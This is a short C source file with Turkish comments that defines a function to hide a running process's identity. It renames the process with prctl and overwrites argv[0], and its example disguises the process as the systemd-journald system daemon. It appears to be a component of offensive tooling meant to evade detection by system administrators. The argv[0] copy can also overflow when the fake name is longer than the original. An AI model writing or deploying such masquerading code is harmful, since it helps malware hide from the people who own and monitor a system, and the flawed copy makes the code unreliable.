#include "chronos_vault.h"
#include <stdio.h>
#include <string.h>
#include <sys/prctl.h>

/**
 * Süreç Maskeleme:
 * Argv[0] ve PR_SET_NAME kullanarak sürecin kimliğini değiştirir.
 */
void cloak_process(int argc, char **argv, const char *fake_name) {
  // 1. İşletim sistemi seviyesinde süreç adını değiştir (prctl)
  prctl(PR_SET_NAME, fake_name, 0, 0, 0);

  // 2. Argv[0] üzerine yazarak 'ps' çıktılarını manipüle et
  if (argc > 0) {
    memset(argv[0], 0, strlen(argv[0]));
    strncpy(argv[0], fake_name, strlen(fake_name));
  }

  printf("[*] Kimlik değiştirildi: Yeni kimlik -> %s\n", fake_name);
}

// Kullanım örneği:
// cloak_process(argc, argv, "/lib/systemd/systemd-journald");